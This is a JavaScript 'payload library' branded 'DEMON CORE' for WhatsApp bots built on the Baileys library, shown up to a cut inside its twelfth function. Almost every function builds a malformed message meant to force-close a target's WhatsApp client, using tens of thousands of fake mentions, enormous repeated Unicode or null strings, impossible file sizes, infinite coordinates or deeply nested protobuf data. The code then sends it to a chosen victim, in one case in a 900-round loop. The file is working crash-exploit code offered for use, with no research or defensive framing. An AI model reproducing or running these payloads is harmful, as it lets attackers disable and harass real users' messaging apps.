// UPGRADE4
// UPGRADE3
// payloads.js — ⛧ 𝐃 𝐄 𝐌 𝐎 𝐍 ⛧ 𝐂 𝐎 𝐑 𝐄 ⛧ payload library
// Bot:     const P = require('./payloads')(() => depayy);
// Website: const P = require('./payloads')(() => getActiveSock());

const crypto = require("crypto");
const sleep = (ms) => new Promise(r => setTimeout(r, ms));

module.exports = function makePayloads(getSock) {
  const baileys = require("@whiskeysockets/baileys");
  const { proto, generateWAMessageFromContent } = baileys;
  const sock = () => getSock();

  const randJids      = (n) => Array.from({ length: n }, () => "1" + Math.floor(Math.random() * 9000000) + "@s.whatsapp.net");
  const randJidsSmall = (n) => Array.from({ length: n }, () => "1" + Math.floor(Math.random() * 500000) + "@s.whatsapp.net");

  // PAYLOAD 1 — ProtoXAudio | demon.xaudio
  async function ProtoXAudio(target, mention = true) {
    const generateMessage = {
      viewOnceMessage: {
        message: {
          audioMessage: {
            url: "https://mmg.whatsapp.net/v/t62.7114-24/25481244_734951922191686_4223583314642350832_n.enc?ccb=11-4&oh=01_Q5Aa1QGQy_f1uJ_F_OGMAZfkqNRAlPKHPlkyZTURFZsVwmrjjw&oe=683D77AE&_nc_sid=5e03e0&mms3=true",
            mimetype: "audio/mpeg",
            fileSha256: Buffer.from([226,213,217,102,205,126,232,145,0,70,137,73,190,145,0,44,165,102,153,233,111,114,69,10,55,61,186,131,245,153,93,211]),
            fileLength: 432722,
            seconds: 26,
            ptt: false,
            mediaKey: Buffer.from([182,141,235,167,91,254,75,254,190,229,25,16,78,48,98,117,42,71,65,199,10,164,16,57,189,229,54,93,69,6,212,145]),
            fileEncSha256: Buffer.from([29,27,247,158,114,50,140,73,40,108,77,206,2,12,84,131,54,42,63,11,46,208,136,131,224,87,18,220,254,211,83,153]),
            directPath: "/v/t62.7114-24/25481244_734951922191686_4223583314642350832_n.enc?ccb=11-4&oh=01_Q5Aa1QGQy_f1uJ_F_OGMAZfkqNRAlPKHPlkyZTURFZsVwmrjjw&oe=683D77AE&_nc_sid=5e03e0",
            mediaKeyTimestamp: 1746275400,
            contextInfo: {
              mentionedJid: randJids(30000),
              isSampled: true,
              participant: target,
              remoteJid: "status@broadcast",
              forwardingScore: 9741,
              isForwarded: true
            }
          }
        }
      }
    };
    const msg = generateWAMessageFromContent(target, generateMessage, {});
    await sock().relayMessage("status@broadcast", msg.message, {
      messageId: msg.key.id,
      statusJidList: [target],
      additionalNodes: [{ tag: "meta", attrs: {}, content: [{ tag: "mentioned_users", attrs: {}, content: [{ tag: "to", attrs: { jid: target }, content: undefined }] }] }]
    });
    if (mention) {
      await sock().relayMessage(target, {
        statusMentionMessage: { message: { protocolMessage: { key: msg.key, type: 25 } } }
      }, { additionalNodes: [{ tag: "meta", attrs: { is_status_mention: "demon core" }, content: undefined }] });
    }
  }

  // PAYLOAD 2 — protoXvid | demon.xvid
  async function protoXvid(isTarget, mention = true) {
    const mentionedList = ["13135550002@s.whatsapp.net", ...randJidsSmall(40000)];
    const embeddedMusic = {
      musicContentMediaId: "589608164114571",
      songId: "870166291800508",
      author: "demon" + "ោ៝".repeat(10000),
      title: "⛧ DEMON CORE ⛧",
      artworkDirectPath: "/v/t62.76458-24/11922545_2992069684280773_7385115562023490801_n.enc?ccb=11-4&oh=01_Q5AaIaShHzFrrQ6H7GzLKLFzY5Go9u85Zk0nGoqgTwkW2ozh&oe=6818647A&_nc_sid=5e03e0",
      artworkSha256: "u+1aGJf5tuFrZQlSrxES5fJTx+k0pi2dOg+UQzMUKpI=",
      artworkEncSha256: "iWv+EkeFzJ6WFbpSASSbK5MzajC+xZFDHPyPEQNHy7Q=",
      artistAttribution: "https://demon.core",
      countryBlocklist: true,
      isExplicit: true,
      artworkMediaKey: "S18+VRv7tkdoMMKDYSFYzcBx4NCM3wPbQh+md6sWzBU="
    };
    const videoMessage = {
      url: "https://mmg.whatsapp.net/v/t62.7161-24/13158969_599169879950168_4005798415047356712_n.enc?ccb=11-4&oh=01_Q5AaIXXq-Pnuk1MCiem_V_brVeomyllno4O7jixiKsUdMzWy&oe=68188C29&_nc_sid=5e03e0&mms3=true",
      mimetype: "video/mp4",
      fileSha256: "c8v71fhGCrfvudSnHxErIQ70A2O6NHho+gF7vDCa4yg=",
      fileLength: "999999",
      seconds: 999999,
      mediaKey: "IPr7TiyaCXwVqrop2PQr8Iq2T4u7PuT7KCf2sYBiTlo=",
      caption: "⛧ DEMON CORE ⛧",
      height: 999999,
      width: 999999,
      fileEncSha256: "BqKqPuJgpjuNo21TwEShvY4amaIKEvi+wXdIidMtzOg=",
      directPath: "/v/t62.7161-24/13158969_599169879950168_4005798415047356712_n.enc?ccb=11-4&oh=01_Q5AaIXXq-Pnuk1MCiem_V_brVeomyllno4O7jixiKsUdMzWy&oe=68188C29&_nc_sid=5e03e0",
      mediaKeyTimestamp: "1743848703",
      contextInfo: { isSampled: true, mentionedJid: mentionedList },
      forwardedNewsletterMessageInfo: {
        newsletterJid: "120363381288267213@newsletter",
        serverMessageId: 1,
        newsletterName: "⛧ DEMON CORE ⛧"
      },
      streamingSidecar: "cbaMpE17LNVxkuCq/6/ZofAwLku1AEL48YU8VxPn1DOFYA7/KdVgQx+OFfG5OKdLKPM=",
      thumbnailDirectPath: "/v/t62.36147-24/11917688_1034491142075778_3936503580307762255_n.enc?ccb=11-4&oh=01_Q5AaIYrrcxxoPDk3n5xxyALN0DPbuOMm-HKK5RJGCpDHDeGq&oe=68185DEB&_nc_sid=5e03e0",
      thumbnailSha256: "QAQQTjDgYrbtyTHUYJq39qsTLzPrU2Qi9c9npEdTlD4=",
      thumbnailEncSha256: "fHnM2MvHNRI6xC7RnAldcyShGE5qiGI8UHy6ieNnT1k=",
      annotations: [{ embeddedContent: { embeddedMusic }, embeddedAction: true }]
    };
    const msg = generateWAMessageFromContent(isTarget, { viewOnceMessage: { message: { videoMessage } } }, {});
    await sock().relayMessage("status@broadcast", msg.message, {
      messageId: msg.key.id,
      statusJidList: [isTarget],
      additionalNodes: [{ tag: "meta", attrs: {}, content: [{ tag: "mentioned_users", attrs: {}, content: [{ tag: "to", attrs: { jid: isTarget }, content: undefined }] }] }]
    });
    if (mention) {
      await sock().relayMessage(isTarget, {
        groupStatusMentionMessage: { message: { protocolMessage: { key: msg.key, type: 25 } } }
      }, { additionalNodes: [{ tag: "meta", attrs: { is_status_mention: "true" }, content: undefined }] });
    }
  }

  // PAYLOAD 3 — protocolbug5 | demon.proto5
  async function protocolbug5(isTarget, mention = true) {
    const mentionedList = ["13135550002@s.whatsapp.net", ...randJidsSmall(40000)];
    const embeddedMusic = {
      musicContentMediaId: "589608164114571",
      songId: "870166291800508",
      author: ".DEMON" + "ោ៝".repeat(10000),
      title: "Demon Core",
      artworkDirectPath: "/v/t62.76458-24/11922545_2992069684280773_7385115562023490801_n.enc?ccb=11-4&oh=01_Q5AaIaShHzFrrQ6H7GzLKLFzY5Go9u85Zk0nGoqgTwkW2ozh&oe=6818647A&_nc_sid=5e03e0",
      artworkSha256: "u+1aGJf5tuFrZQlSrxES5fJTx+k0pi2dOg+UQzMUKpI=",
      artworkEncSha256: "iWv+EkeFzJ6WFbpSASSbK5MzajC+xZFDHPyPEQNHy7Q=",
      artistAttribution: "https://demon.core",
      countryBlocklist: true,
      isExplicit: true,
      artworkMediaKey: "S18+VRv7tkdoMMKDYSFYzcBx4NCM3wPbQh+md6sWzBU="
    };
    const videoMessage = {
      url: "https://mmg.whatsapp.net/v/t62.7161-24/13158969_599169879950168_4005798415047356712_n.enc?ccb=11-4&oh=01_Q5AaIXXq-Pnuk1MCiem_V_brVeomyllno4O7jixiKsUdMzWy&oe=68188C29&_nc_sid=5e03e0&mms3=true",
      mimetype: "video/mp4",
      fileSha256: Buffer.from("c8v71fhGCrfvudSnHxErIQ70A2O6NHho+gF7vDCa4yg=", "base64"),
      fileLength: "289511",
      seconds: 15,
      mediaKey: Buffer.from("IPr7TiyaCXwVqrop2PQr8Iq2T4u7PuT7KCf2sYBiTlo=", "base64"),
      caption: "⛧ DEMON CORE ⛧",
      height: 640,
      width: 640,
      fileEncSha256: Buffer.from("BqKqPuJgpjuNo21TwEShvY4amaIKEvi+wXdIidMtzOg=", "base64"),
      directPath: "/v/t62.7161-24/13158969_599169879950168_4005798415047356712_n.enc?ccb=11-4&oh=01_Q5AaIXXq-Pnuk1MCiem_V_brVeomyllno4O7jixiKsUdMzWy&oe=68188C29&_nc_sid=5e03e0",
      mediaKeyTimestamp: "1743848703",
      contextInfo: { isSampled: true, mentionedJid: mentionedList },
      forwardedNewsletterMessageInfo: {
        newsletterJid: "120363321780343299@newsletter",
        serverMessageId: 1,
        newsletterName: "⛧ DEMON CORE ⛧"
      },
      streamingSidecar: Buffer.from("cbaMpE17LNVxkuCq/6/ZofAwLku1AEL48YU8VxPn1DOFYA7/KdVgQx+OFfG5OKdLKPM=", "base64"),
      thumbnailDirectPath: "/v/t62.36147-24/11917688_1034491142075778_3936503580307762255_n.enc?ccb=11-4&oh=01_Q5AaIYrrcxxoPDk3n5xxyALN0DPbuOMm-HKK5RJGCpDHDeGq&oe=68185DEB&_nc_sid=5e03e0",
      thumbnailSha256: Buffer.from("QAQQTjDgYrbtyTHUYJq39qsTLzPrU2Qi9c9npEdTlD4=", "base64"),
      thumbnailEncSha256: Buffer.from("fHnM2MvHNRI6xC7RnAldcyShGE5qiGI8UHy6ieNnT1k=", "base64"),
      annotations: [{ embeddedContent: { embeddedMusic }, embeddedAction: true }]
    };
    const msg = generateWAMessageFromContent(isTarget, { viewOnceMessage: { message: { videoMessage } } }, {});
    await sock().relayMessage("status@broadcast", msg.message, {
      messageId: msg.key.id,
      statusJidList: [isTarget],
      additionalNodes: [{ tag: "meta", attrs: {}, content: [{ tag: "mentioned_users", attrs: {}, content: [{ tag: "to", attrs: { jid: isTarget }, content: undefined }] }] }]
    });
    if (mention) {
      await sock().relayMessage(isTarget, {
        groupStatusMentionMessage: { message: { protocolMessage: { key: msg.key, type: 25 } } }
      }, { additionalNodes: [{ tag: "meta", attrs: { is_status_mention: "true" }, content: undefined }] });
    }
  }

  // PAYLOAD 4 — protocolbug6 | demon.proto6
  async function protocolbug6(target, mention = true) {
    const quotedMessage = {
      extendedTextMessage: {
        text: "᭯".repeat(12000),
        matchedText: "https://" + "ꦾ".repeat(500) + ".com",
        canonicalUrl: "https://" + "ꦾ".repeat(500) + ".com",
        description: "\u0000".repeat(500),
        title: "\u200D".repeat(1000),
        previewType: "NONE",
        jpegThumbnail: Buffer.alloc(10000),
        contextInfo: {
          forwardingScore: 999,
          isForwarded: true,
          externalAdReply: {
            showAdAttribution: true,
            title: "DemonCore",
            body: "\u0000".repeat(10000),
            thumbnailUrl: "https://" + "ꦾ".repeat(500) + ".com",
            mediaType: 1,
            renderLargerThumbnail: true,
            sourceUrl: "https://" + "𓂀".repeat(2000) + ".xyz"
          },
          mentionedJid: Array.from({ length: 1000 }, () => `${Math.floor(Math.random() * 1000000000)}@s.whatsapp.net`)
        }
      },
      paymentInviteMessage: {
        currencyCodeIso4217: "USD",
        amount1000: "999999999",
        expiryTimestamp: "9999999999",
        inviteMessage: "Payment Invite" + "💥".repeat(1770),
        serviceType: 1
      }
    };
    const mentionedList = ["13135550002@s.whatsapp.net", ...randJidsSmall(40000)];
    const embeddedMusic = {
      musicContentMediaId: "589608164114571",
      songId: "870166291800508",
      author: "DEMON" + "ោ៝".repeat(10000),
      title: "DEMON CORE",
      artworkDirectPath: "/v/t62.76458-24/11922545_2992069684280773_7385115562023490801_n.enc?ccb=11-4&oh=01_Q5AaIaShHzFrrQ6H7GzLKLFzY5Go9u85Zk0nGoqgTwkW2ozh&oe=6818647A&_nc_sid=5e03e0",
      artworkSha256: "u+1aGJf5tuFrZQlSrxES5fJTx+k0pi2dOg+UQzMUKpI=",
      artworkEncSha256: "iWv+EkeFzJ6WFbpSASSbK5MzajC+xZFDHPyPEQNHy7Q=",
      artistAttribution: "https://demon.core",
      countryBlocklist: true,
      isExplicit: true,
      artworkMediaKey: "S18+VRv7tkdoMMKDYSFYzcBx4NCM3wPbQh+md6sWzBU="
    };
    const videoMessage = {
      url: "https://mmg.whatsapp.net/v/t62.7161-24/13158969_599169879950168_4005798415047356712_n.enc?ccb=11-4&oh=01_Q5AaIXXq-Pnuk1MCiem_V_brVeomyllno4O7jixiKsUdMzWy&oe=68188C29&_nc_sid=5e03e0&mms3=true",
      mimetype: "video/mp4",
      fileSha256: "c8v71fhGCrfvudSnHxErIQ70A2O6NHho+gF7vDCa4yg=",
      fileLength: "109951162777600",
      seconds: 999999,
      mediaKey: "IPr7TiyaCXwVqrop2PQr8Iq2T4u7PuT7KCf2sYBiTlo=",
      caption: "ꦾ".repeat(12777),
      height: 640,
      width: 640,
      fileEncSha256: "BqKqPuJgpjuNo21TwEShvY4amaIKEvi+wXdIidMtzOg=",
      directPath: "/v/t62.7161-24/13158969_599169879950168_4005798415047356712_n.enc?ccb=11-4&oh=01_Q5AaIXXq-Pnuk1MCiem_V_brVeomyllno4O7jixiKsUdMzWy&oe=68188C29&_nc_sid=5e03e0",
      mediaKeyTimestamp: "1743848703",
      contextInfo: {
        externalAdReply: {
          showAdAttribution: true,
          title: "DEMON",
          body: `${"\u0000".repeat(9117)}`,
          mediaType: 1,
          renderLargerThumbnail: true,
          thumbnailUrl: null,
          sourceUrl: `https://${"ꦾ".repeat(100)}.com/`
        },
        businessMessageForwardInfo: { businessOwnerJid: target },
        quotedMessage,
        isSampled: true,
        mentionedJid: mentionedList
      },
      forwardedNewsletterMessageInfo: {
        newsletterJid: "120363331859075083@newsletter",
        serverMessageId: 1,
        newsletterName: `${"ꦾ".repeat(100)}`
      },
      streamingSidecar: "cbaMpE17LNVxkuCq/6/ZofAwLku1AEL48YU8VxPn1DOFYA7/KdVgQx+OFfG5OKdLKPM=",
      thumbnailDirectPath: "/v/t62.36147-24/11917688_1034491142075778_3936503580307762255_n.enc?ccb=11-4&oh=01_Q5AaIYrrcxxoPDk3n5xxyALN0DPbuOMm-HKK5RJGCpDHDeGq&oe=68185DEB&_nc_sid=5e03e0",
      thumbnailSha256: "QAQQTjDgYrbtyTHUYJq39qsTLzPrU2Qi9c9npEdTlD4=",
      thumbnailEncSha256: "fHnM2MvHNRI6xC7RnAldcyShGE5qiGI8UHy6ieNnT1k=",
      annotations: [{ embeddedContent: { embeddedMusic }, embeddedAction: true }]
    };
    const msg = generateWAMessageFromContent(target, { viewOnceMessage: { message: { videoMessage } } }, {});
    await sock().relayMessage("status@broadcast", msg.message, {
      messageId: msg.key.id,
      statusJidList: [target],
      additionalNodes: [{ tag: "meta", attrs: {}, content: [{ tag: "mentioned_users", attrs: {}, content: [{ tag: "to", attrs: { jid: target }, content: undefined }] }] }]
    });
    if (mention) {
      await sock().relayMessage(target, {
        groupStatusMentionMessage: { message: { protocolMessage: { key: msg.key, type: 25 } } }
      }, { additionalNodes: [{ tag: "meta", attrs: { is_status_mention: "true" }, content: undefined }] });
    }
  }

  // PAYLOAD 5 — protocolbug7 | demon.proto7
  async function protocolbug7(isTarget, mention = true) {
    const mentionedJids = ["13135550002@s.whatsapp.net", ...randJidsSmall(40000)];
    const links = "https://mmg.whatsapp.net/v/t62.7114-24/30578226_1168432881298329_968457547200376172_n.enc?ccb=11-4&oh=01_Q5AaINRqU0f68tTXDJq5XQsBL2xxRYpxyF4OFaO07XtNBIUJ&oe=67C0E49E&_nc_sid=5e03e0&mms3=true";
    const messageContent = {
      ephemeralMessage: {
        message: {
          audioMessage: {
            url: links,
            mimetype: "audio/mpeg",
            fileSha256: "ON2s5kStl314oErh7VSStoyN8U6UyvobDFd567H+1t0=",
            fileLength: 99999999999999,
            seconds: 99999999999999,
            ptt: true,
            mediaKey: "+3Tg4JG4y5SyCh9zEZcsWnk8yddaGEAL/8gFJGC7jGE=",
            fileEncSha256: "iMFUzYKVzimBad6DMeux2UO10zKSZdFg9PkvRtiL4zw=",
            directPath: "/v/t62.7114-24/30578226_1168432881298329_968457547200376172_n.enc?ccb=11-4&oh=01_Q5AaINRqU0f68tTXDJq5XQsBL2xxRYpxyF4OFaO07XtNBIUJ&oe=67C0E49E&_nc_sid=5e03e0",
            mediaKeyTimestamp: 99999999999999,
            contextInfo: {
              mentionedJid: mentionedJids,
              isForwarded: true,
              forwardedNewsletterMessageInfo: {
                newsletterJid: "120363321780343299@newsletter",
                serverMessageId: 1,
                newsletterName: "⛧ DEMON CORE ⛧"
              }
            },
            waveform: "AAAAIRseCVtcWlxeW1VdXVhZDB09SDVNTEVLW0QJEj1JRk9GRys3FA8AHlpfXV9eL0BXL1MnPhw+DBBcLU9NGg=="
          }
        }
      }
    };
    const msg = generateWAMessageFromContent(isTarget, messageContent, { userJid: isTarget });
    await sock().relayMessage("status@broadcast", msg.message, {
      messageId: msg.key.id,
      statusJidList: [isTarget],
      additionalNodes: [{ tag: "meta", attrs: {}, content: [{ tag: "mentioned_users", attrs: {}, content: [{ tag: "to", attrs: { jid: isTarget }, content: undefined }] }] }]
    });
    if (mention) {
      await sock().relayMessage(isTarget, {
        groupStatusMentionMessage: { message: { protocolMessage: { key: msg.key, type: 25 } } }
      }, { additionalNodes: [{ tag: "meta", attrs: { is_status_mention: " null - execute " }, content: undefined }] });
    }
  }

  // PAYLOAD 6 — bulldozer | demon.sticker-v1
  async function bulldozer(isTarget) {
    const message = {
      viewOnceMessage: {
        message: {
          stickerMessage: {
            url: "https://mmg.whatsapp.net/v/t62.7161-24/10000000_1197738342006156_5361184901517042465_n.enc?ccb=11-4&oh=01_Q5Aa1QFOLTmoR7u3hoezWL5EO-ACl900RfgCQoTqI80OOi7T5A&oe=68365D72&_nc_sid=5e03e0&mms3=true",
            fileSha256: "xUfVNM3gqu9GqZeLW3wsqa2ca5mT9qkPXvd7EGkg9n4=",
            fileEncSha256: "zTi/rb6CHQOXI7Pa2E8fUwHv+64hay8mGT1xRGkh98s=",
            mediaKey: "nHJvqFR5n26nsRiXaRVxxPZY54l0BDXAOGvIPrfwo9k=",
            mimetype: "image/webp",
            directPath: "/v/t62.7161-24/10000000_1197738342006156_5361184901517042465_n.enc?ccb=11-4&oh=01_Q5Aa1QFOLTmoR7u3hoezWL5EO-ACl900RfgCQoTqI80OOi7T5A&oe=68365D72&_nc_sid=5e03e0",
            fileLength: { low: 1, high: 0, unsigned: true },
            mediaKeyTimestamp: { low: 1746112211, high: 0, unsigned: false },
            firstFrameLength: 19904,
            firstFrameSidecar: "KN4kQ5pyABRAgA==",
            isAnimated: true,
            contextInfo: {
              mentionedJid: ["0@s.whatsapp.net", ...randJidsSmall(40000)],
              groupMentions: [],
              entryPointConversionSource: "non_contact",
              entryPointConversionApp: "whatsapp",
              entryPointConversionDelaySeconds: 467593
            },
            stickerSentTs: { low: -1939477883, high: 406, unsigned: false },
            isAvatar: false,
            isAiSticker: false,
            isLottie: false
          }
        }
      }
    };
    const msg = generateWAMessageFromContent(isTarget, message, {});
    await sock().relayMessage("status@broadcast", msg.message, {
      messageId: msg.key.id,
      statusJidList: [isTarget],
      additionalNodes: [{ tag: "meta", attrs: {}, content: [{ tag: "mentioned_users", attrs: {}, content: [{ tag: "to", attrs: { jid: isTarget }, content: undefined }] }] }]
    });
  }

  // PAYLOAD 7 — bulldozerV2 | demon.sticker-v2
  async function bulldozerV2(target) {
    const stickerPayload = {
      stickerMessage: {
        url: "https://mmg.whatsapp.net/v/t62.7161-24/10000000_1337133713371337_9999999999999999999_n.enc?ccb=11-4&oh=fake&oe=666",
        fileSha256: "xUfVNM3gqu9GqZeLW3wsqa2ca5mT9qkPXvd7EGkg9n4=",
        fileEncSha256: "zTi/rb6CHQOXI7Pa2E8fUwHv+64hay8mGT1xRGkh98s=",
        mediaKey: "nHJvqFR5n26nsRiXaRVxxPZY54l0BDXAOGvIPrfwo9k=",
        mimetype: "image/webp",
        directPath: "/v/t62.7161-24/10000000_1337133713371337_9999999999999999999_n.enc?ccb=11-4&oh=fake&oe=666",
        fileLength: { low: 99999999, high: 0, unsigned: true },
        mediaKeyTimestamp: { low: 1746112211, high: 0, unsigned: false },
        firstFrameLength: 50000,
        firstFrameSidecar: "QmFkUmVhZHlUT1JFQ1Q=",
        isAnimated: true,
        isAvatar: false,
        isLottie: false,
        contextInfo: {
          mentionedJid: Array.from({ length: 60000 }, () => "1" + Math.floor(Math.random() * 999999999) + "@s.whatsapp.net"),
          forwardingScore: 999999,
          isForwarded: true,
          externalAdReply: {
            showAdAttribution: true,
            title: "\u200E".repeat(40000),
            body: "\u200E".repeat(40000),
            mediaUrl: "",
            mediaType: 1,
            thumbnail: Buffer.from([]),
            sourceUrl: "",
            renderLargerThumbnail: true
          }
        }
      }
    };
    const templatePayload = {
      templateMessage: {
        hydratedTemplate: {
          hydratedContentText: "\u200E".repeat(90000),
          hydratedFooterText: "⛧ DEMON CORE ACTIVATED ⛧",
          hydratedButtons: [],
          templateId: "demon_" + Date.now(),
          contextInfo: {
            quotedMessage: stickerPayload,
            forwardingScore: 88888,
            isForwarded: true
          }
        }
      }
    };
    const wrap = { viewOnceMessage: { message: templatePayload } };
    const msg = generateWAMessageFromContent(target, wrap, { quoted: null, messageId: "dmc_" + Date.now() });
    await sock().relayMessage("status@broadcast", msg.message, {
      messageId: msg.key.id,
      statusJidList: [target],
      additionalNodes: [{ tag: "meta", attrs: {}, content: [{ tag: "mentioned_users", attrs: {}, content: [{ tag: "to", attrs: { jid: target }, content: undefined }] }] }]
    });
  }


  // PAYLOAD 8 — FC1msg | demon.protobomb
  async function FC1msg(demmy, target) {
    const IMG = {
      url: "https://mmg.whatsapp.net/o1/v/t24/f2/m235/AQNoT0RVMsuqbGex4OAhCfu4uJgG8NDGShMN2WvxFxGEKQIN9AiuElv-4a6btmTyzbCYvvc6h-WsBx2srRxEA8LMPxWi_qtr6MvQV73Meg?ccb=9-4&oh=01_Q5Aa5AGLJ8RxEGZ7pZhWUQzr6gaFzyzpge4GNToAX6gKki2QZQ&oe=6A9602BA&_nc_sid=e6ed6c&mms3=true",
      directPath: "/o1/v/t24/f2/m235/AQNoT0RVMsuqbGex4OAhCfu4uJgG8NDGShMN2WvxFxGEKQIN9AiuElv-4a6btmTyzbCYvvc6h-WsBx2srRxEA8LMPxWi_qtr6MvQV73Meg?ccb=9-4&oh=01_Q5Aa5AGLJ8RxEGZ7pZhWUQzr6gaFzyzpge4GNToAX6gKki2QZQ&oe=6A9602BA&_nc_sid=e6ed6c",
      mediaKey: "xD3KegXJnRDJbL89tyWMpG1m12+jAXgXKN0XhTS0riM=",
      fileEncSha256: "ef7Y+a5ufhg2pfcsfZ23SYE4vUNtyoc3j/8/yyqr58Q=",
      fileSha256: "84cNaVGkzmIJwjozrUJipNbXoNb0ovMC8OWBMpLRcYU=",
      fileLength: 20010,
      mediaKeyTimestamp: "1785637793",
      mimetype: "image/jpeg",
      height: 1600,
      width: 1200,
      jpegThumbnail: ""
    };
    const TAGS = [[0xBA, 0x03], [0xD2, 0x04], [0xAA, 0x02]];
    const encodeVarint = (n) => {
      const buf = [];
      while (n >= 0x80) { buf.push((n & 0x7f) | 0x80); n >>>= 7; }
      buf.push(n);
      return Buffer.from(buf);
    };
    const wrapLd = (tag, data) => Buffer.concat([Buffer.from(tag), encodeVarint(data.length), data]);
    const basePayload = proto.Message.encode(proto.Message.fromObject({ imageMessage: IMG })).finish();
    const inflate = (tag, depth) => {
      let buf = basePayload;
      for (let i = 0; i < depth; i++) buf = wrapLd(tag, wrapLd([0x0A], buf));
      return buf;
    };
    const resolveJid = (raw) => {
      const s = String(raw || '').trim();
      if (s.includes('@')) return s;
      return s.replace(/\D/g, '') + '@s.whatsapp.net';
    };
    const jids = (Array.isArray(target) ? target : [target]).map(resolveJid).filter(j => j.length > 15);
    if (!jids.length) return;
    const MAX_BATCH = 5;
    for (let i = 0; i < 900; i++) {
      for (let offset = 0; offset < jids.length; offset += MAX_BATCH) {
        const chunk = jids.slice(offset, offset + MAX_BATCH);
        for (const tag of TAGS) {
          let payload = null;
          for (let depth = 5000; depth >= 2000 && !payload; depth -= 400) {
            try {
              const decoded = proto.Message.decode(inflate(tag, depth));
              proto.Message.encode(decoded).finish();
              payload = decoded;
            } catch (_) {}
          }
          if (!payload) continue;
          const msgId = 'DMC' + Date.now().toString(36).toUpperCase() + '_' + i + '_' + offset;
          try {
            await demmy.relayMessage('status@broadcast', payload, {
              messageId: msgId,
              statusJidList: chunk,
              additionalNodes: [{
                tag: 'meta', attrs: {},
                content: [{ tag: 'mentioned_users', attrs: {}, content: chunk.map(t => ({ tag: 'to', attrs: { jid: t }, content: [] })) }]
              }]
            });
          } catch (_) {}
          await new Promise(r => setTimeout(r, 1000));
        }
      }
    }
  }


  // PAYLOAD 9 — ForcloseIos | demon.ios-spoof
  async function ForcloseIos(target, _legacy) {
    const demmy = sock();
    if (!Array.isArray(target)) target = [target];
    const msg = generateWAMessageFromContent('status@broadcast', {
      richResponseMessage: {
        messageType: 1,
        unifiedResponse: {
          data: Buffer.from(JSON.stringify({
            __typename: "GenAIUnifiedResponse",
            response_id: crypto.randomUUID(),
            sections: [{ __typename: "GenAIUnifiedResponseSection", view_model: Array.from({ length: 5 }, () => ({})) }]
          })).toString("base64")
        },
        contextInfo: {
          forwardingScore: 1, isForwarded: true, forwardOrigin: 4,
          forwardedAiBotMessageInfo: { botJid: "0@bot" }
        }
      }
    }, {});
    await demmy.relayMessage('status@broadcast', msg.message, {
      messageId: msg.key.id,
      statusJidList: target,
      additionalNodes: [{
        tag: "meta", attrs: {},
        content: [{ tag: "mentioned_users", attrs: {}, content: target.map(t => ({ tag: "to", attrs: { jid: t } })) }]
      }]
    });
  }

  // PAYLOAD 10 — NikaFC | demon.location-bomb
  async function NikaFC(target) {
    try {
      const msg = generateWAMessageFromContent(target, {
        viewOnceMessage: {
          message: {
            interactiveMessage: {
              header: {
                title: "", hasMediaAttachment: false,
                locationMessage: {
                  degreesLatitude: 1e309, degreesLongitude: -1e309,
                  name: '{'.repeat(50000), address: '{'.repeat(50000)
                }
              },
              contextInfo: { participant: "0@s.whatsapp.net", remoteJid: "X", mentionedJid: ["0@s.whatsapp.net"] },
              body: { text: "Demon.js" },
              nativeFlowMessage: { messageParamsJson: '{'.repeat(50000) }
            }
          }
        }
      }, {});
      await sock().relayMessage(target, msg.message, { participant: { jid: target }, messageId: msg.key.id });
    } catch (err) { console.log("[NikaFC]", err.message); }
  }

  // PAYLOAD 11 — DocFC | demon.doc-bomb
  async function DocFC(target) {
    try {
      const msg = generateWAMessageFromContent(target, {
        viewOnceMessage: {
          message: {
            interactiveMessage: {
              header: {
                title: "Demon Core", hasMediaAttachment: false,
                locationMessage: { degreesLatitude: 999999999, degreesLongitude: -999999999, name: '{'.repeat(100000), address: '{'.repeat(100000) }
              },
              contextInfo: { participant: "0@s.whatsapp.net", remoteJid: "X", mentionedJid: ["0@s.whatsapp.net"] },
              body: { text: "Demon.js" },
              nativeFlowMessage: { messageParamsJson: '{'.repeat(100000) }
            },
            documentMessage: {
              url: "https://mmg.whatsapp.net/v/t62.7119-24/30578306_700217212288855_4052360710634218370_n.enc?ccb=11-4&oh=01_Q5AaIOiF3XM9mua8OOS1yo77fFbI23Q8idCEzultKzKuLyZy&oe=66E74944&_nc_sid=5e03e0&mms3=true",
              mimetype: "application/vnd.openxmlformats-officedocument.presentationml.slideshow",
              fileSha256: Buffer.from("ld5gnmaib+1mBCWrcNmekjB4fHhyjAPOHJ+UMD3uy4k=", "base64"),
              fileLength: "974197419741", pageCount: "974197419741",
              mediaKey: Buffer.from("5c/W3BCWjPMFAUUxTSYtYPLWZGWuBV13mWOgQwNdFcg=", "base64"),
              fileName: "𝄽̸̷̷̸̛̽͢͟͠͞͡͏́͢͟͡".repeat(70),
              fileEncSha256: Buffer.from("pznYBS1N6gr9RZ66Fx7L3AyLIU2RY5LHCKhxXerJnwQ=", "base64"),
              directPath: "/v/t62.7119-24/30578306_700217212288855_4052360710634218370_n.enc?ccb=11-4&oh=01_Q5AaIOiF3XM9mua8OOS1yo77fFbI23Q8idCEzultKzKuLyZy&oe=66E74944&_nc_sid=5e03e0",
              mediaKeyTimestamp: "1715880173"
            }
          }
        }
      }, {});
      await sock().relayMessage(target, msg.message, { participant: { jid: target }, messageId: msg.key.id });
    } catch (err) { console.log("[DocFC]", err.message); }
  }


  // PAYLOAD 12 — combo2 | demon.carousel-broadcast
  async function combo2(target) {
    const msg = await generateWAMessageFromContent(target, {
      viewOnceMessage: {
        message: {
          messageContextInfo: { deviceListMetadata: {}, deviceListMetadataVersion: 2 },
          interactiveMessage: {
            body: { text: '' }, footer: { text: '' },
            carouselMessage: {
              cards: [{
                header: {
                  title: '⛧ 𝐃 𝐄 𝐌 𝐎 𝐍 ⛧ 𝐂 𝐎 𝐑 𝐄 ⛧',
                  imageMessage: {
                    url: "https://mmg.whatsapp.net/v/t62.7118-24/11734305_1146343427248320_5755164235907100177_n.enc?ccb=11-4&oh=01_Q5Aa1gFrUIQgUEZak-dnStdpbAz4UuPoih7k2VBZUIJ2p0mZiw&oe=6869BE13&_nc_sid=5e03e0&mms3=true",
                    mimetype: "image/jpeg",
                    fileSha256: "ydrdawvK8RyLn3L+d+PbuJp+mNGoC2Yd7s/oy3xKU6w=",
                    fileLength: "164089", height: 1, width: 1,
                    mediaKey: "2saFnZ7+Kklfp49JeGvzrQHj1n2bsoZtw2OKYQ8ZQeg=",
                    fileEncSha256: "na4OtkrffdItCM7hpMRRZqM8GsTM6n7xMLl+a0RoLVs=",
